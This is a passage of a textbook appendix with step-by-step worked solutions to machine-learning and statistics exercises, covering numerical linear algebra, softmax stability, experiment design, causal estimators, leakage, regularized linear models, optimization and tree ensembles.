# Appendix B: Worked Solutions to All Chapter Exercises

This appendix provides complete, step-by-step mathematical derivations, numerical calculations, and systems architecture solutions for all sixty-six exercises across Chapters 1 through 22.
This appendix provides complete, step-by-step mathematical derivations, numerical calculations, and systems architecture solutions for all sixty-six exercises across Chapters 1 through 22.

## Chapter 1 Solutions — The Geometry of Data and Floating-Point Reality

### Solution 1.1

**(a) Matrix norms and condition numbers:** Given singular values $\sigma_1 = 12$, $\sigma_2 = 4$, $\sigma_3 = 3$, and $\sigma_4 = 1$ for $\mathbf{W} \in \mathbb{R}^{4 \times 4}$, the spectral norm equals the largest singular value, $\|\mathbf{W}\|_2 = \sigma_1 = 12$. The Frobenius norm equals the Euclidean norm of the singular spectrum:

$$
\|\mathbf{W}\|_F = \sqrt{\sigma_1^2 + \sigma_2^2 + \sigma_3^2 + \sigma_4^2} = \sqrt{144 + 16 + 9 + 1} = \sqrt{170} \approx 13.0384
$$

The $L_2$ condition number is $\kappa(\mathbf{W}) = \sigma_1 / \sigma_4 = 12 / 1 = 12$. Forming the Gram matrix $\mathbf{W}^\top\mathbf{W}$ squares every singular value ($\lambda_i(\mathbf{W}^\top\mathbf{W}) = \sigma_i^2$), yielding $\kappa(\mathbf{W}^\top\mathbf{W}) = 144 / 1 = 144 = \kappa(\mathbf{W})^2$.

**(b) Eckart-Young rank-$2$ approximation:** By the Eckart-Young-Mirsky theorem, truncating at rank $k = 2$ leaves exact spectral error $\|\mathbf{W} - \mathbf{W}_2\|_2 = \sigma_3 = 3$ and exact Frobenius error

$$
\|\mathbf{W} - \mathbf{W}_2\|_F = \sqrt{\sigma_3^2 + \sigma_4^2} = \sqrt{9 + 1} = \sqrt{10} \approx 3.1623
$$

The fraction of total Frobenius energy retained by $\mathbf{W}_2$ is $(\sigma_1^2 + \sigma_2^2) / \sum_{i=1}^4 \sigma_i^2 = (144 + 16) / 170 = 160 / 170 = 16 / 17 \approx 94.12\%$.

**(c) Consistent versus large-residual least-squares perturbation sensitivity:** For a square nonsingular linear system with $\kappa = 12$, relative right-hand-side perturbations are amplified by at most $\kappa(\mathbf{W}) = 12$. For an inconsistent overdetermined least-squares fit with $\kappa(\mathbf{A}) = 12$ and residual angle $\theta = 84^\circ$ ($\cos 84^\circ \approx 0.1045$), the first-order relative error multiplier rises to $\kappa(\mathbf{A}) / \cos 84^\circ \approx 12 / 0.1045 \approx 114.83$—a $9.57\times$ increase driven entirely by the large orthogonal fit residual ($\|\mathbf{A}\mathbf{x}\|_2 \ll \|\mathbf{b}\|_2$).

### Solution 1.2

**(a) Reverse-mode VJP derivations via Frobenius trace differentials:** Take the first-order matrix differential of $\mathbf{Z} = \mathbf{X} + \mathbf{X}\mathbf{W}_1\mathbf{W}_2^\top$:

$$
d\mathbf{Z} = d\mathbf{X} + d\mathbf{X}\,\mathbf{W}_1\mathbf{W}_2^\top + \mathbf{X}\,d\mathbf{W}_1\,\mathbf{W}_2^\top + \mathbf{X}\mathbf{W}_1\,d\mathbf{W}_2^\top
$$

Substitute $d\mathbf{Z}$ into the data-loss differential $d\ell = \langle \bar{\mathbf{Z}}, d\mathbf{Z} \rangle_F = \mathrm{tr}(\bar{\mathbf{Z}}^\top d\mathbf{Z})$ and apply cyclic trace invariance $\mathrm{tr}(\mathbf{A}\mathbf{B}\mathbf{C}) = \mathrm{tr}(\mathbf{C}\mathbf{A}\mathbf{B})$ alongside $\langle \mathbf{M}, d\mathbf{N}^\top \rangle_F = \langle \mathbf{M}^\top, d\mathbf{N} \rangle_F$:

1. **Input VJP ($\nabla_{\mathbf{X}}\mathcal{L}$):** Isolating $d\mathbf{X}$ gives $\langle \bar{\mathbf{Z}}, d\mathbf{X}(\mathbf{I}_d + \mathbf{W}_1\mathbf{W}_2^\top) \rangle_F = \langle \bar{\mathbf{Z}}(\mathbf{I}_d + \mathbf{W}_2\mathbf{W}_1^\top), d\mathbf{X} \rangle_F$, hence $\nabla_{\mathbf{X}}\mathcal{L} = \bar{\mathbf{Z}} + (\bar{\mathbf{Z}}\mathbf{W}_2)\mathbf{W}_1^\top \in \mathbb{R}^{B \times d}$.
2. **First adapter factor VJP ($\nabla_{\mathbf{W}_1}\mathcal{L}$):** Isolating $d\mathbf{W}_1$ gives $\langle \bar{\mathbf{Z}}, \mathbf{X}\,d\mathbf{W}_1\,\mathbf{W}_2^\top \rangle_F = \langle \mathbf{X}^\top\bar{\mathbf{Z}}\mathbf{W}_2, d\mathbf{W}_1 \rangle_F$. Adding $\nabla_{\mathbf{W}_1}\big(\frac{\lambda}{2}\|\mathbf{W}_1\|_F^2\big) = \lambda\mathbf{W}_1$ yields $\nabla_{\mathbf{W}_1}\mathcal{L} = \mathbf{X}^\top(\bar{\mathbf{Z}}\mathbf{W}_2) + \lambda\mathbf{W}_1 \in \mathbb{R}^{d \times r}$.
3. **Second adapter factor VJP ($\nabla_{\mathbf{W}_2}\mathcal{L}$):** Isolating $d\mathbf{W}_2$ gives $\langle \bar{\mathbf{Z}}, \mathbf{X}\mathbf{W}_1\,d\mathbf{W}_2^\top \rangle_F = \langle \bar{\mathbf{Z}}^\top(\mathbf{X}\mathbf{W}_1), d\mathbf{W}_2 \rangle_F$. Adding $\lambda\mathbf{W}_2$ yields $\nabla_{\mathbf{W}_2}\mathcal{L} = \bar{\mathbf{Z}}^\top(\mathbf{X}\mathbf{W}_1) + \lambda\mathbf{W}_2 \in \mathbb{R}^{d \times r}$.

**(b) Asymptotic FLOP complexity:** Caching $\mathbf{H} = \mathbf{X}\mathbf{W}_1 \in \mathbb{R}^{B \times r}$ from the forward pass and forming $\bar{\mathbf{H}} = \bar{\mathbf{Z}}\mathbf{W}_2 \in \mathbb{R}^{B \times r}$ once evaluates all three gradients ($\bar{\mathbf{Z}} + \bar{\mathbf{H}}\mathbf{W}_1^\top$, $\mathbf{X}^\top\bar{\mathbf{H}}$, and $\bar{\mathbf{Z}}^\top\mathbf{H}$) in $O(Bdr)$ operations ($\approx 8Bdr$ FLOPs), achieving a $d/r$ reduction compared to the $O(Bd^2)$ ($\approx 4Bd^2$ FLOPs) backward pass of a dense $d \times d$ layer when $r \ll d$.

### Solution 1.3

**(a) Exponential overflow thresholds:** Solving $\exp(z_{\max}) = \mathrm{MAX\_FLOAT}$ gives $z_{\max} = \ln(\mathrm{MAX\_FLOAT})$. For IEEE `float16`, $\ln(65{,}504) \approx 11.0899$; for IEEE `float32`, $\ln(3.4028235 \times 10^{38}) \approx 88.7228$. Any raw logit exceeding $11.09$ in `float16` overflows naive `exp(z)` to $+\infty$.

**(b) Hand evaluation on $\mathbf{z} = [80.0, 82.0, 79.0, -\infty]^\top$:** The slice maximum is $c = 82.0$, giving shifted vector $\mathbf{z} - c = [-2.0, 0.0, -3.0, -\infty]^\top$. Summing shifted exponentials yields $S = e^{-2} + e^0 + e^{-3} + e^{-\infty} \approx 0.135335 + 1.000000 + 0.049787 + 0.0 = 1.185122$, so $\ln S \approx 0.169846$ and

$$
\mathrm{LSE}(\mathbf{z}) = 82.0 + 0.169846 \approx 82.1698, \qquad \ln\mathrm{softmax}(\mathbf{z}) = \mathbf{z} - \mathrm{LSE}(\mathbf{z}) \approx [-2.1698, -0.1698, -3.1698, -\infty]^\top
$$

**(c) All-$-\infty$ mask guard:** When an entire row equals $[-\infty, -\infty, -\infty, -\infty]^\top$, its maximum is $c = -\infty$. Unguarded `logits - c` evaluates $(-\infty) - (-\infty) = \text{NaN}$ under IEEE-754 rules, poisoning downstream reductions and gradients. Mathematically, $\mathrm{LSE}([-\infty, \dots, -\infty]^\top) = \ln(0) = -\infty$, and `log_softmax` on a completely masked row must output $[-\infty, -\infty, -\infty, -\infty]^\top$ (zero probability mass everywhere after exponentiation).

---

## Chapter 2 Solutions — Uncertainty, Information, Experimentation, and Causal Uplift

### Solution 2.1

**(a) Elastic-prior MAP equivalence:** Under $y_i \mid \mathbf{x}_i, \mathbf{w} \sim \mathcal{N}(\mathbf{x}_i^\top\mathbf{w}, \sigma^2)$ and $p(\mathbf{w}) \propto \exp\!\big(-\frac{1}{2\tau^2}\|\mathbf{w}\|_2^2 - \frac{1}{b}\|\mathbf{w}\|_1\big)$, the negative log-posterior up to additive constants is $\frac{1}{2\sigma^2}\|\mathbf{X}\mathbf{w} - \mathbf{y}\|_2^2 + \frac{1}{2\tau^2}\|\mathbf{w}\|_2^2 + \frac{1}{b}\|\mathbf{w}\|_1$. Multiplying by $\sigma^2 / n$ normalizes the empirical risk to sample-averaged form:

$$
\mathcal{J}_{\mathrm{MAP}}(\mathbf{w}) = \frac{1}{2n}\|\mathbf{X}\mathbf{w} - \mathbf{y}\|_2^2 + \frac{\sigma^2}{2n\tau^2}\|\mathbf{w}\|_2^2 + \frac{\sigma^2}{nb}\|\mathbf{w}\|_1
$$

Matching $\frac{\lambda_{L_2}}{2}\|\mathbf{w}\|_2^2 + \lambda_{L_1}\|\mathbf{w}\|_1$ identifies $\lambda_{L_2} = \frac{\sigma^2}{n\tau^2}$ and $\lambda_{L_1} = \frac{\sigma^2}{nb}$, showing how fixed Bayesian priors scale inversely with dataset size $n$.

**(b) Logit-space Cross-Entropy Hessian and nullspace:** Differentiating $\nabla_{\mathbf{z}}\mathcal{L}_{\mathrm{CE}} = \mathbf{p}(\mathbf{z}) - \mathbf{y}$ with respect to $\mathbf{z}$ (noting $\mathbf{y} \in \Delta^{K-1}$ is constant wrt $\mathbf{z}$) yields $\mathbf{H}_{\mathbf{z}} = \mathbf{J}_{\mathrm{softmax}}(\mathbf{z}) = \mathrm{diag}(\mathbf{p}) - \mathbf{p}\mathbf{p}^\top$. For any vector $\mathbf{v} \in \mathbb{R}^K$:

$$
\mathbf{v}^\top\mathbf{H}_{\mathbf{z}}\mathbf{v} = \sum_{k=1}^K p_k v_k^2 - \left(\sum_{k=1}^K p_k v_k\right)^2 = \mathbb{E}_{k \sim \mathbf{p}}[v_k^2] - \big(\mathbb{E}_{k \sim \mathbf{p}}[v_k]\big)^2 = \mathrm{Var}_{k \sim \mathbf{p}}(v_k) \ge 0
$$

Because $p_k > 0$ for all finite logits $\mathbf{z} \in \mathbb{R}^K$, $\mathrm{Var}_{k \sim \mathbf{p}}(v_k) = 0$ holds if and only if $v_1 = \dots = v_K = c$. Hence $\mathcal{N}(\mathbf{H}_{\mathbf{z}}) = \mathrm{span}(\mathbf{1}_K)$, reflecting exact translation invariance $\mathrm{softmax}(\mathbf{z} + c\mathbf{1}_K) = \mathrm{softmax}(\mathbf{z})$.

### Solution 2.2

**(a) `CUPED` sample-size and runtime sizing:** With $z_{0.975} = 1.96$, $z_{0.80} = 0.84$, $\sigma = 24.0$, and $\mathrm{MDE} = 0.60$:

$$
n_{\mathrm{raw}} = \left\lceil \frac{2(1.96 + 0.84)^2 (24.0^2)}{0.60^2} \right\rceil = \lceil 15.68 \times 1{,}600 \rceil = 25{,}088\text{ merchants per arm}
$$

Across both arms ($50{,}176$ total merchants) at $50{,}000$ arrivals/day ($25{,}000$/arm/day), unadjusted runtime is $25{,}088 / 25{,}000 \approx 1.0035\text{ days}$ ($24.1\text{ hours}$). Applying `CUPED` at $\rho = 0.75$ shrinks variance by $1 - \rho^2 = 1 - 0.5625 = 0.4375$, reducing required traffic to $n_{\mathrm{CUPED}} = \lceil 25{,}088 \times 0.4375 \rceil = 10{,}976$ merchants per arm ($21{,}952$ total) and cutting runtime by $56.25\%$ to $0.4390\text{ days}$ ($10.5\text{ hours}$).

**(b) Benjamini-Hochberg versus Benjamini-Yekutieli ($m = 6, q = 0.05$):** For sorted $p$-values $[0.002, 0.008, 0.019, 0.031, 0.140, 0.520]$, BH thresholds $\frac{k}{6}(0.05)$ are $[0.00833, 0.01667, 0.02500, 0.03333, 0.04167, 0.05000]$; since $p_{(4)} = 0.031 \le 0.03333$ while $p_{(5)} = 0.140 > 0.04167$, $k_{\mathrm{BH}}^* = 4$ (**4 rejections**). Under negative correlation, the harmonic factor is $H_6 = 1 + \frac{1}{2} + \frac{1}{3} + \frac{1}{4} + \frac{1}{5} + \frac{1}{6} = \frac{147}{60} = 2.45$, giving $m H_6 = 14.7$ and BY thresholds $\frac{k}{14.7}(0.05) \approx [0.00340, 0.00680, 0.01020, 0.01361, 0.01701, 0.02041]$. Only $p_{(1)} = 0.002 \le 0.00340$ passes, so $k_{\mathrm{BY}}^* = 1$ (**1 rejection**).

### Solution 2.3

**(a) Doubly-robust consistency proof:** Using $TY = TY(1)$ and $(1-T)Y = (1-T)Y(0)$, rearrange $\psi$ into potential-outcome brackets:

$$
\psi = \left[\frac{T Y(1)}{\tilde{e}(\mathbf{X})} - \frac{T - \tilde{e}(\mathbf{X})}{\tilde{e}(\mathbf{X})}\tilde{\mu}_1(\mathbf{X})\right] - \left[\frac{(1 - T)Y(0)}{1 - \tilde{e}(\mathbf{X})} + \frac{T - \tilde{e}(\mathbf{X})}{1 - \tilde{e}(\mathbf{X})}\tilde{\mu}_0(\mathbf{X})\right]
$$

Conditioning on $\mathbf{X}$ under unconfoundedness implies $\mathbb{E}[TY(1) \mid \mathbf{X}] = e^*(\mathbf{X})\mu_1^*(\mathbf{X})$ and $\mathbb{E}[(1-T)Y(0) \mid \mathbf{X}] = (1 - e^*(\mathbf{X}))\mu_0^*(\mathbf{X})$.
- *Case 1 ($\tilde{e} = e^*$, arbitrary $\tilde{\mu}_1, \tilde{\mu}_0$):* $\mathbb{E}[T - e^*(\mathbf{X}) \mid \mathbf{X}] = 0$ annihilates both nuisance regression multipliers, leaving $\mathbb{E}[\psi \mid \mathbf{X}] = \mu_1^*(\mathbf{X}) - \mu_0^*(\mathbf{X})$.
- *Case 2 ($\tilde{\mu}_t = \mu_t^*$, arbitrary $\tilde{e} \in (\epsilon, 1-\epsilon)$):* The first bracket's conditional expectation equals $\frac{e^*(\mathbf{X})}{\tilde{e}(\mathbf{X})}\mu_1^*(\mathbf{X}) - \frac{e^*(\mathbf{X}) - \tilde{e}(\mathbf{X})}{\tilde{e}(\mathbf{X})}\mu_1^*(\mathbf{X}) = \mu_1^*(\mathbf{X})$, and symmetrically the second equals $\mu_0^*(\mathbf{X})$. Taking outer expectation over $\mathbf{X}$ yields $\mathbb{E}[\psi] = \mathbb{E}[Y(1) - Y(0)] = \mathrm{ATE}$ in both cases.

**(b) Single-unit numerical score and overlap blowup:** Substituting $T_1 = 1, y_1 = 1, \hat{\mu}_1 = 0.60, \hat{\mu}_0 = 0.25, \hat{e} = 0.20$ yields $\psi_1 = (0.60 - 0.25) + \frac{1(1.0 - 0.60)}{0.20} - 0 = 0.35 + 2.00 = 2.35$. As $\hat{e}(\mathbf{x}) \to 0$, the squared inverse-propensity weight scales as $1/\hat{e}(\mathbf{x})^2$ across treated events occurring with true probability $e^*(\mathbf{x})$, driving conditional score variance $\mathrm{Var}(\psi \mid \mathbf{X} = \mathbf{x})$ to $+\infty$ at rate $\Theta\big(e^*(\mathbf{x})/\hat{e}(\mathbf{x})^2\big)$ (reducing to $\Theta\big(1/e^*(\mathbf{x})\big)$ when $\hat{e}(\mathbf{x}) = e^*(\mathbf{x})$) unless strict overlap holds and propensities are clipped.

---

## Chapter 3 Solutions — Framing Machine Learning Problems and Defeating Data Leakage

### Solution 3.1

**(a) Precision collapse under $\pi = 0.002$:** With $\mathrm{TPR} = 0.85$ and $\mathrm{FPR} = 0.015$, true positive mass is $\pi\,\mathrm{TPR} = 0.002 \times 0.85 = 0.0017$ while false positive mass is $(1 - \pi)\mathrm{FPR} = 0.998 \times 0.015 = 0.01497$. Therefore:

$$
\mathrm{PPV} = \frac{0.0017}{0.0017 + 0.01497} = \frac{0.0017}{0.01667} \approx 0.1020\;(10.20\%)
$$

The false-to-true alarm ratio is $0.01497 / 0.0017 \approx 8.81$ legitimate customer wire holds per true fraud intercepted.

**(b) Transaction-dependent Bayes threshold:** Substituting $C_{\mathrm{FP}} = 18$ and $C_{\mathrm{FN}}(v) = v + 32$ into $\tau^*(v) = C_{\mathrm{FP}} / (C_{\mathrm{FP}} + C_{\mathrm{FN}}(v))$ yields $\tau^*(v) = \frac{18}{v + 50}$. At $v = \$50$, $\tau^*(50) = 18 / 100 = 0.180$; at $v = \$1{,}768$, $\tau^*(1{,}768) = 18 / 1{,}818 = 1 / 101 \approx 0.00990$.

### Solution 3.2

**(a) Clipped selective-label `IPW` and IEEE-754 `NaN` propagation:** Evaluating strictly over approved applicants $\{i : a_i = 1\}$ with floor $\epsilon = 0.02$ gives

$$
\mathcal{L}_{\mathrm{IPW}}(\boldsymbol{\theta}) = \frac{1}{n}\sum_{i:\,a_i = 1} \frac{\ell\big(y_i, \hat{y}_{\boldsymbol{\theta}}(\mathbf{x}_i)\big)}{\max\!\big(\pi_0(A = 1 \mid \mathbf{x}_i),\; 0.02\big)}
$$

The maximum single-row weight is $1 / 0.02 = 50.0$ (versus $1 / 0.002 = 500.0$ unclipped, reducing worst-case squared weight variance contribution $100\times$ in exchange for modest boundary truncation bias on $\pi_0 < 0.02$). Writing a full-table sum $\frac{1}{n}\sum_{i=1}^n a_i \ell(\text{NaN}, \hat{y}_i) / \dots$ multiplies `0.0 * NaN` on rejected rows ($a_i = 0$), which IEEE-754 evaluates to `NaN`, corrupting the entire loss and gradient vector.

**(b) Global preprocessing leakage pathway:** When covariates drift upward over time ($\mu_{\mathrm{val}} > \mu_{\mathrm{train}}$), global standardization uses $\mu_{\mathrm{global}} = \frac{n_{\mathrm{tr}}\mu_{\mathrm{tr}} + n_{\mathrm{va}}\mu_{\mathrm{va}}}{n_{\mathrm{tr}} + n_{\mathrm{va}}} > \mu_{\mathrm{tr}}$, shifting every training coordinate downward by a deterministic offset proportional to future drift $(\mu_{\mathrm{va}} - \mu_{\mathrm{tr}})$, while global median imputation injects future distribution medians directly into missing training cells before fold separation.

### Solution 3.3

**(a) Rubin's missingness classification and pipeline design:**
- *(i) Arterial lactate drawn on suspected shock:* **`MNAR`**, because $P(M = 1 \mid \mathbf{Z}_{\mathrm{obs}}, \mathbf{Z}_{\mathrm{mis}})$ depends on unrecorded bedside shock signs tightly coupled to unobserved high lactate $Z_{\mathrm{mis}}$. For $L_2$ logistic regression, impute with fold-fitted median *plus* an explicit `lactate_isna` binary indicator; for LightGBM, pass raw `NaN` for native loss-minimizing child routing (optionally retaining `lactate_isna` for cross-splits).
- *(ii) Questionnaire skipped more often by older patients:* **`MAR`**, because `age` $\in \mathbf{Z}_{\mathrm{obs}}$ is observed for all rows and $P(M \mid \text{age}, Z_{\mathrm{mis}}) = P(M \mid \text{age})$. Use fold-fitted conditional imputation (e.g., ridge/iterative imputer on $\mathbf{Z}_{\mathrm{obs}}$ + `_isna` indicator) for logistic regression, and native `NaN` routing for LightGBM.
- *(iii) $1\%$ router buffer packet drops:* **`MCAR`**, because $P(\mathbf{M} \mid \mathbf{Z}) = 0.01$ independently of all clinical values. Fold-fitted median + `_isna` indicator for logistic regression; native `NaN` routing for LightGBM.

**(b) Four-bin `PSI` calculation:** Summing $(p_b - q_b)\ln(p_b / q_b)$ across $\mathbf{p} = [0.30, 0.30, 0.30, 0.10]$ and $\mathbf{q} = [0.20, 0.25, 0.30, 0.25]$:
- Bin 1: $(0.30 - 0.20)\ln(1.5) \approx 0.10 \times 0.405465 = 0.040547$.
- Bin 2: $(0.30 - 0.25)\ln(1.2) \approx 0.05 \times 0.182322 = 0.009116$.
- Bin 3: $(0.30 - 0.30)\ln(1.0) = 0.000000$.
- Bin 4 (`NaN`): $(0.10 - 0.25)\ln(0.4) = 0.15\ln(2.5) \approx 0.15 \times 0.916291 = 0.137444$.

Total $\mathrm{PSI}(P, Q) = 0.040547 + 0.009116 + 0 + 0.137444 \approx 0.1871\text{ nats}$. Because $0.10 \le 0.1871 < 0.25$, this fires a **moderate drift warning** dominated ($73.5\%$) by the missingness jump from $10\%$ to $25\%$.

---

## Chapter 4 Solutions — Linear Models, Sparsity Geometry, and Convex Optimization

### Solution 4.1

**(a) Unbiased `OLS` parameter MSE:** With $\sigma^2 = 1.0$, $\sigma_1 = 30$, and $\sigma_2 = 0.5$:

$$
\mathbb{E}\!\left[\|\hat{\mathbf{w}}_{\mathrm{OLS}} - \mathbf{w}^*\|_2^2\right] = \sigma^2\!\left(\frac{1}{\sigma_1^2} + \frac{1}{\sigma_2^2}\right) = \frac{1}{900} + \frac{1}{0.25} \approx 0.001111 + 4.000000 = 4.001111
$$

**(b) Ridge bias-variance trade-off at $\lambda = 0.005$ ($n\lambda = 2.5$):** Along canonical right singular vectors ($\mathbf{V} = \mathbf{I}_2$), $\hat{w}_{\mathrm{Ridge},j}$ has shrinkage factor $\frac{\sigma_j^2}{\sigma_j^2 + n\lambda}$, giving unsquared coordinate bias $\mathrm{Bias}_j = -\frac{n\lambda}{\sigma_j^2 + n\lambda}w_j^*$ and variance $\mathrm{Var}_j = \frac{\sigma^2\sigma_j^2}{(\sigma_j^2 + n\lambda)^2}$:
- Axis 1 ($\sigma_1^2 = 900$, $\sigma_1^2 + n\lambda = 902.5$): $\mathrm{Bias}_1 = -2.5 / 902.5 = -1 / 361 \approx -0.002770$, $\mathrm{Bias}_1^2 = (1 / 361)^2 \approx 7.67 \times 10^{-6}$, and $\mathrm{Var}_1 = 900 / 902.5^2 \approx 0.001105$ ($\mathrm{MSE}_1 \approx 0.001113$).
- Axis 2 ($\sigma_2^2 = 0.25$, $\sigma_2^2 + n\lambda = 2.75$): $\mathrm{Bias}_2 = -2.5 / 2.75 = -10 / 11 \approx -0.909091$, $\mathrm{Bias}_2^2 = 100 / 121 \approx 0.826446$, and $\mathrm{Var}_2 = 0.25 / 2.75^2 = 4 / 121 \approx 0.033058$ ($\mathrm{MSE}_2 = 104 / 121 \approx 0.859504$).

Summing gives $\mathbb{E}[\|\hat{\mathbf{w}}_{\mathrm{Ridge}} - \mathbf{w}^*\|_2^2] \approx 0.860617 < 4.001111$, slashing parameter MSE by $78.5\%$ relative to BLUE `OLS`.

**(c) `scikit-learn` `alpha` refit scaling:** On 5-fold CV ($n_{\mathrm{fold}} = 400$), `Ridge(alpha=2.0)` enforces $\lambda = 2.0 / 400 = 0.005$; refitting on $n = 500$ rows requires `Ridge(alpha=2.5)` ($\alpha_{\mathrm{Ridge}} = n\lambda = 500 \times 0.005$). Because `Lasso(alpha)` already averages squared loss by $1/(2n)$, `Lasso(alpha=0.005)` remains unchanged at $0.005$.

### Solution 4.2

**(a) Subdifferential derivation of $S_\tau(z)$:** For $\phi(w) = \frac{1}{2}(w - z)^2 + \tau|w|$ ($\tau > 0$), $0 \in \partial\phi(w) = (w - z) + \tau\partial|w|$ splits into three exhaustive cases:
1. $w > 0 \implies \partial|w| = \{+1\} \implies w = z - \tau > 0 \iff z > \tau$.
2. $w < 0 \implies \partial|w| = \{-1\} \implies w = z + \tau < 0 \iff z < -\tau$.
3. $w = 0 \implies \partial|0| = [-1, +1] \implies 0 \in -z + [-\tau, +\tau] \iff |z| \le \tau$.

Combining the three cases yields $w^* = \mathrm{sign}(z)\max(|z| - \tau, 0) = S_\tau(z)$.

**(b) Exact zeroing threshold $\lambda_{\max}$:** At $\mathbf{w} = \mathbf{0}$, $\partial\mathcal{F}(\mathbf{0}) = -\frac{1}{n}\mathbf{X}^\top\mathbf{y} + \lambda[-1, +1]^d$. Thus $\mathbf{0} \in \partial\mathcal{F}(\mathbf{0})$ holds if and only if $\frac{1}{n}|(\mathbf{X}^\top\mathbf{y})_j| \le \lambda$ for all $j$, yielding $\lambda_{\max} = \frac{1}{n}\|\mathbf{X}^\top\mathbf{y}\|_\infty$. For $n = 100$ and $\mathbf{X}^\top\mathbf{y} = [18.0, -42.0, 25.0]^\top$, $\|\mathbf{X}^\top\mathbf{y}\|_\infty = 42.0$ and $\lambda_{\max} = 42.0 / 100 = 0.42$.

### Solution 4.3

**(a) Smoothness, strong convexity, and step size:** The Hessian is $\nabla^2\mathcal{L}(\mathbf{w}) = \frac{1}{n}\mathbf{X}^\top\mathbf{D}(\mathbf{w})\mathbf{X} + \lambda\mathbf{I}_d$ with $0 < D_{ii} = p_i(1 - p_i) \le \frac{1}{4}$. For every unit vector $\|\mathbf{u}\|_2 = 1$, $\lambda \le \mathbf{u}^\top\nabla^2\mathcal{L}(\mathbf{w})\mathbf{u} \le \frac{1}{4n}\|\mathbf{X}\mathbf{u}\|_2^2 + \lambda \le \frac{1}{4n}\sigma_{\max}(\mathbf{X})^2 + \lambda$. Substituting $n = 1{,}000$, $\sigma_{\max}(\mathbf{X}) = 200$, and $\lambda = 10^{-3}$ gives $\mu = 0.001$, $L = \frac{40{,}000}{4{,}000} + 0.001 = 10.001$, condition ratio $\kappa = L/\mu = 10{,}001$, and safe step size $\eta = 1/L = 1 / 10.001 \approx 0.09999$.

**(b) Iteration complexity and lookahead braking:** Shrinking suboptimality by $10^{-6}$ ($\ln 10^6 \approx 13.8155$) takes roughly $\kappa\ln 10^6 = 10{,}001 \times 13.8155 \approx 138{,}169$ full-batch passes under Gradient Descent versus $\sqrt{\kappa}\ln 10^6 = \sqrt{10{,}001} \times 13.8155 \approx 1{,}382$ passes under Nesterov `NAG` ($100\times$ speedup). Because `NAG` evaluates $\nabla\mathcal{L}(\mathbf{y}_t)$ *after* extrapolating momentum to $\mathbf{y}_t$, rising curvature ahead of $\mathbf{w}_t$ brakes momentum immediately rather than overshooting into Heavy-Ball oscillations.

---

## Chapter 5 Solutions — Decision Trees, Gradient Boosting Machines, and Tabular Foundation Models

### Solution 5.1

**(a) Pure bagging ensemble variance and asymptotic floor ($m_{\mathrm{try}} = d$):** With $B = 200$ unbiased base regression trees ($\mathrm{Bias} = 0$), pointwise variance $\sigma^2 = 4.0$, pairwise correlation $\rho_{\mathrm{bag}} = 0.75$, and irreducible target noise $\sigma_\epsilon^2 = 1.0$, ensemble prediction variance equals:

$$
\mathrm{Var}_{\mathrm{bag}}(200) = \rho_{\mathrm{bag}}\sigma^2 + \frac{1 - \rho_{\mathrm{bag}}}{B}\sigma^2 = 0.75(4.0) + \frac{0.25}{200}(4.0) = 3.000 + 0.005 = 3.005
$$

Adding irreducible noise $\sigma_\epsilon^2 = 1.0$ yields total expected $\mathrm{MSE}_{\mathrm{bag}}(200) = 3.005 + 1.000 = \mathbf{4.005}$. Taking $B \to \infty$ eliminates only the Monte Carlo sampling term $\frac{1 - \rho_{\mathrm{bag}}}{B}\sigma^2 \to 0$, trapping infinite-tree bagging at the correlation floor $\mathrm{Var}_{\mathrm{bag}}(\infty) = \rho_{\mathrm{bag}}\sigma^2 = 3.000$ and $\mathrm{MSE}_{\mathrm{bag}}(\infty) = \mathbf{4.000}$.

**(b) Subsampled Random Forest variance and crossover tree count ($m_{\mathrm{try}} = \lfloor d / 3 \rfloor$):** Under node-level feature subsampling ($\rho_{\mathrm{rf}} = 0.20, \sigma_{\mathrm{rf}}^2 = 4.8$), $200$-tree prediction variance drops to:

$$
\mathrm{Var}_{\mathrm{rf}}(200) = 0.20(4.8) + \frac{0.80}{200}(4.8) = 0.9600 + 0.0192 = 0.9792 \quad \Longrightarrow \quad \mathrm{MSE}_{\mathrm{rf}}(200) = \mathbf{1.9792}
$$

cutting ensemble variance by $67.4\%$ despite each individual tree being slightly noisier. Solving $\mathrm{MSE}_{\mathrm{rf}}(B) < \mathrm{MSE}_{\mathrm{bag}}(\infty) = 4.000$ requires $0.96 + \frac{3.84}{B} < 3.00 \iff \frac{3.84}{B} < 2.04 \iff B > \frac{3.84}{2.04} = \frac{32}{17} \approx 1.8824$. Even **$B_{\min} = 2$ decorrelated Random Forest trees** ($\mathrm{MSE}_{\mathrm{rf}}(2) = 1.0 + 0.96 + 1.92 = 3.88 < 4.00$) strictly beat an infinite pure-bagging ensemble.

### Solution 5.2

**(a) Second-order statistics, interior split degeneracy, and pure missingness gain:** Under $\ell(y, \hat{y}) = \frac{1}{2}(y - \hat{y})^2$ evaluated at $\hat{y}_i^{(0)} = 0$, per-row derivatives are $g_i = \hat{y}_i^{(0)} - y_i = -y_i$ and $h_i = 1$. Aggregating across the $n_{\mathrm{obs}} = 8$ observed rows ($\sum y_i = 4.0$) and $n_{\mathrm{nan}} = 4$ missing rows ($\sum y_i = 12.0$) yields $(G_{\mathrm{obs}}, H_{\mathrm{obs}}) = (-4.0,\; 8.0)$, $(G_{\mathrm{nan}}, H_{\mathrm{nan}}) = (-12.0,\; 4.0)$, and parent totals $(G, H) = (-16.0,\; 12.0)$. Because all eight observed rows share the constant coordinate $x_i = 10.0$, zero strict inequalities $x_{(k)} < x_{(k+1)}$ exist among observed values, so standard interior threshold search returns zero candidates. Testing the pure missingness split ($x_i \le +\infty$ routing observed rows Left and `NaN` rows Right) with $\lambda = 2.0$ and $\gamma = 0.50$ gives:

$$
\mathcal{G}_{\mathrm{miss}} = \frac{1}{2}\!\left[\frac{(-4.0)^2}{8.0 + 2.0} + \frac{(-12.0)^2}{4.0 + 2.0} - \frac{(-16.0)^2}{12.0 + 2.0}\right] - 0.50 = \frac{1}{2}\!\left[1.60 + 24.00 - \frac{128}{7}\right] - 0.50 = \frac{128}{35} - \frac{1}{2} = \frac{221}{70} \approx \mathbf{3.1571}
$$

The closed-form Newton leaf weights are $w_L^* = -\frac{G_{\mathrm{obs}}}{H_{\mathrm{obs}} + \lambda} = -\frac{-4.0}{10.0} = \mathbf{+0.40}$ (observed mean shrunk toward zero by $\lambda$) and $w_R^* = -\frac{G_{\mathrm{nan}}}{H_{\mathrm{nan}} + \lambda} = -\frac{-12.0}{6.0} = \mathbf{+2.00}$ (capturing the elevated `MNAR` risk).

**(b) Split-pruning threshold $\gamma_{\max}$:** Tree construction rejects the split whenever $\mathcal{G}_{\mathrm{miss}} \le 0$, which occurs for all leaf complexity penalties $\gamma \ge \gamma_{\max} = \frac{128}{35} \approx \mathbf{3.6571}$.

### Solution 5.3

